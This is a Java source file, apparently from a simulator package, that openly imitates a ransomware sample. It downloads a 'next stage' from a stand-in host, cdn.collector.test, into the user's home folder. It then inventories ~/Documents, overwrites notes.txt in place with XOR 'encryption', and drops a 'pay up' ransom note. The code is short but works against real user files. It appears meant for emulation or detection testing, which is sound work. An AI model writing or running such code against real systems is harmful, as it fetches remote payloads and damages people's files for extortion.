package dev.javabyte.guest.sim;

import java.io.FileOutputStream;
import java.io.IOException;
import java.net.URL;
import java.nio.ByteBuffer;
import java.nio.channels.Channels;
import java.nio.channels.FileChannel;
import java.nio.channels.SeekableByteChannel;
import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.FileVisitResult;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.SimpleFileVisitor;
import java.nio.file.StandardOpenOption;
import java.nio.file.attribute.BasicFileAttributes;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.stream.Collectors;
import java.util.stream.Stream;

/**
 * Imitates a sample written with {@code java.nio.file}: it downloads its next stage through a
 * channel, walks the user's documents with a {@code FileVisitor}, filters by attributes, and
 * encrypts a file in place through a {@code FileChannel}. Each line it prints is what a real
 * JVM prints for the same files.
 */
public final class FileCollector {

    public static void main(String[] args) throws IOException {
        Path home = Paths.get(System.getProperty("user.home"));
        Path documents = home.resolve("Documents");

        // The most copied download snippet there is.
        Path stage = home.resolve("stage.bin");
        try (FileOutputStream out = new FileOutputStream(stage.toFile())) {
            long copied = out.getChannel().transferFrom(
                    Channels.newChannel(new URL("http://cdn.collector.test/stage.bin").openStream()), 0, Long.MAX_VALUE);
            System.out.println("downloaded " + copied);
        }

        List<String> visited = new ArrayList<>();
        Files.walkFileTree(documents, new SimpleFileVisitor<Path>() {
            @Override
            public FileVisitResult preVisitDirectory(Path dir, BasicFileAttributes attributes) {
                return dir.getFileName().toString().equals("cache") ? FileVisitResult.SKIP_SUBTREE : FileVisitResult.CONTINUE;
            }

            @Override
            public FileVisitResult visitFile(Path file, BasicFileAttributes attributes) {
                visited.add(file.getFileName() + ":" + attributes.size());
                return FileVisitResult.CONTINUE;
            }
        });
        Collections.sort(visited);
        System.out.println("visited " + visited);

        List<String> listed = new ArrayList<>();
        try (DirectoryStream<Path> entries = Files.newDirectoryStream(documents, "*.{txt,docx}")) {
            for (Path entry : entries) {
                listed.add(entry.getFileName().toString());
            }
        }
        Collections.sort(listed);
        System.out.println("glob " + listed);

        try (Stream<Path> found = Files.find(documents, 1, (path, attributes) -> attributes.isRegularFile() && attributes.size() > 10)) {
            System.out.println("large " + found.map(path -> path.getFileName().toString()).sorted().collect(Collectors.toList()));
        }
        BasicFileAttributes notes = Files.readAttributes(documents.resolve("notes.txt"), BasicFileAttributes.class);
        System.out.println("notes " + notes.size() + " file=" + notes.isRegularFile() + " dated=" + (notes.lastModifiedTime().toMillis() > 0)
                + " size=" + Files.getAttribute(documents.resolve("notes.txt"), "size"));

        // Encryption in place: read through the channel, write back over the same bytes.
        try (FileChannel channel = FileChannel.open(documents.resolve("notes.txt"), StandardOpenOption.READ, StandardOpenOption.WRITE)) {
            ByteBuffer content = ByteBuffer.allocate((int) channel.size());
            channel.read(content);
            content.flip();
            for (int i = 0; i < content.limit(); i++) {
                content.put(i, (byte) (content.get(i) ^ 0x20));
            }
            channel.position(0);
            channel.write(content);
        }
        try (SeekableByteChannel note = Files.newByteChannel(documents.resolve("README.locked"),
                StandardOpenOption.CREATE, StandardOpenOption.WRITE)) {
            note.write(ByteBuffer.wrap("pay up".getBytes(StandardCharsets.UTF_8)));
        }
        System.out.println("after " + new String(Files.readAllBytes(documents.resolve("notes.txt")), StandardCharsets.UTF_8));
    }
}
